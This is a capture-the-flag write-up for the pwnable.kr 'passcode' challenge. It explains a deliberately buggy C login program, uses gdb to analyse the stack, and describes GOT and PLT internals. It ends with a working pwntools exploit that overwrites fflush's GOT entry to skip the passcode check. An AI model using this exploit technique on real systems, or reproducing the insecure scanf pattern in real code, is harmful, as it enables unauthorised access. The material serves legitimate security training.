# passcode

Mommy told me to make a passcode based login system. My first trial C implementation compiled without any error! Well, there were some compiler warnings, but who cares about that?

## Remote

Direct connection: `nc pwnable.kr 10004`

## Local run

Run `./run.sh`, then connect with `nc 127.0.0.1 10004`.

# Check the complie error

```bash
❯ gcc passcode.c
passcode.c: In function ‘login’:
passcode.c:9:17: warning: format ‘%d’ expects argument of type ‘int *’, but argument 2 has type ‘int’ [-Wformat=]
    9 |         scanf("%d", passcode1);
      |                ~^   ~~~~~~~~~
      |                 |   |
      |                 |   int
      |                 int *
passcode.c:14:17: warning: format ‘%d’ expects argument of type ‘int *’, but argument 2 has type ‘int’ [-Wformat=]
   14 |         scanf("%d", passcode2);
      |                ~^   ~~~~~~~~~
      |                 |   |
      |                 |   int
      |                 int *
```

Oh, Toddler must have forgot that when using scanf, we need to hand over the address. So passcode1 and passcode2 will contain a garbage value.

# Let's read the code

```c

#include <stdio.h>
#include <stdlib.h>

void login(){
	int passcode1;
	int passcode2;

	printf("enter passcode1 : ");
	scanf("%d", passcode1);
	fflush(stdin);

	// ha! mommy told me that 32bit is vulnerable to bruteforcing :)
	printf("enter passcode2 : ");
        scanf("%d", passcode2);

	printf("checking...\n");
	if(passcode1==338150 && passcode2==13371337){
                printf("Login OK!\n");
		setregid(getegid(), getegid());
                system("/bin/cat flag");
        }
        else{
                printf("Login Failed!\n");
		exit(0);
        }
}

void welcome(){
	char name[100];
	printf("enter you name : ");
	scanf("%100s", name);
	printf("Welcome %s!\n", name);
}

int main(){
	printf("Toddler's Secure Login System 1.1 beta.\n");

	welcome();
	login();

	// something after login...
	printf("Now I can safely trust you that you have credential :)\n");
	return 0;
}

```

The code calls `welcome()` then `login()`, but `passcode1`, `passcode2` will never be initialized because it doesn't pass addresss to scanf.

So the stack value set in `welcome()` will remain in `login()`.

It might look like:

// `welcome()` stack
0x00FF name+99
0x00FB name+98
...
0x009B name+0

// `login()` stack
0x00FF passcode1 
0x00F0 passcode2

338150 = 0x000528e6
13371337 = 0x00cc07c9

Let's check.

```
Breakpoint 1, 0x080492f6 in welcome ()
(gdb) p $ebp
$1 = (void *) 0xffbfc178
...
Breakpoint 2, 0x080491fb in login ()
(gdb) p $ebp
$2 = (void *) 0xffbfc178
```

So we have same base pointer for welcome and login, 

```
0x0804934d in welcome ()
(gdb) p $esp
$1 = (void *) 0xff8346e0
```

`$ebp = $esp + 0x78`, in welcome. 
After name entered, memory shows that &name is $esp + 0x8.
(I entered "A" * 100, so where 0x41414141 appears is name.)

```
(gdb) x/64xw $esp
0xffd328c0:	0xf1822da0	0x094231a0	0x41414141	0x41414141
```

Size of name array is 100, so we can write to address less or equal to 

```
$esp + 0x6c(=108) 
= $ebp - 0xc
```

which means,

```
$ebp - 0x70 name
$ebp - 0x6f &name[1]
...
$ebp - 0x0d &name[99]
```

So we need to check whether &passcode1, &passcode2 is in that boundary.
```
0x804927d <login+135>   cmpl   $0x528e6,-0x10(%ebp)
...
0x8049286 <login+144>   cmpl   $0xcc07c9,-0xc(%ebp)
```
Hence, `&passcode1 = $ebp - 0x10 = &name[96]`

But, `&passcode2 = $ebp - 0x0c = &name[100]` which we cannot write...

It means I can't just simply write to passcode1 and passcode2.

What other options do I have?

```c
scanf("%d", passcode1);
```
This means that I can write to any address writen in passcode1.

So... what should I change? I hope I could jump to `0x8049299 <login+163>   call   0x8049090 <puts@plt>`, skipping passcode check.

I don't see any `jmp` or something I can use between scanf and passcode check.

Maybe this is hint.

```
0x804923c <login+70>    call   0x8049060 <fflush@plt>
```

in C code,

```c
fflush(stdin);
```

which is undefined behavior. There must be a reason for this.

```
0x8049060 <fflush@plt>                  jmp    *0x804c014
0x8049066 <fflush@plt+6>                push   $0x10
0x804906b <fflush@plt+11>               jmp    0x8049030
```

And I found the jmp command. 

But what does @plt mean?

PLT is initial for Procedure Linkage Table, which provides jumps for calling dynamic link library funcion.

Since the compiler doesn't know address of the dynamic linked function, so it requires the dynamic linker to write down the address to predefined table, GOT(Global Offset Table).

Then PLT dereference the GOT, jumps to the function.

So given objdump can be understood as following:

fflush's address is saved at 0x804c014, so jump to *0x804c014.

That means, we can set passcode1 = 0x804c014, then set any address we want to go, which is `0x8049299`, the address that gives the flag.

# Let's write the solution.

```python
from pwn import *

p = remote('pwnable.kr', 10004)
p.sendline(b'A'*96 + p32(0x804c014) + b'134517401')
p.interactive()
```

So, we want `&name[96] ~ [99]` to be 0x804c014, so fill 96 A, then p32(0x804c014).

And the scanf recives with int(%d), so 0x8049299 = 134517401.

```bash
python solve.py
[+] Opening connection to 127.0.0.1 on port 10004: Done
[*] Switching to interactive mode
Toddler's Secure Login System 1.1 beta.
enter you name : Welcome AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x14\xc0\x04\x08!
enter passcode1 : \x83\xc4\x10\x83\xec\x0c\x8d\x83\x1e\xe0\xff\xffP\xe8\xfd\xfd\xff\xff\x83\xc4\x10\x83\xec\x08\xffu\xf4\x8d\x83\x1b\xe0\xff\xffP\xe8h\xfe\xff\xff\x83\xc4\x10\x83\xec\x0c\x8d\x831\xe0\xff\xffP\xe8\x16\xfe\xff\xff\x83\xc4\x10\x81}\xf0\xe6(\x05
flag{this_is_a_dummy_flag}
Now I can safely trust you that you have credential :)
[*] Got EOF while reading in interactive
$
[*] Interrupted
[*] Closed connection to 127.0.0.1 port 10004
```

Great.
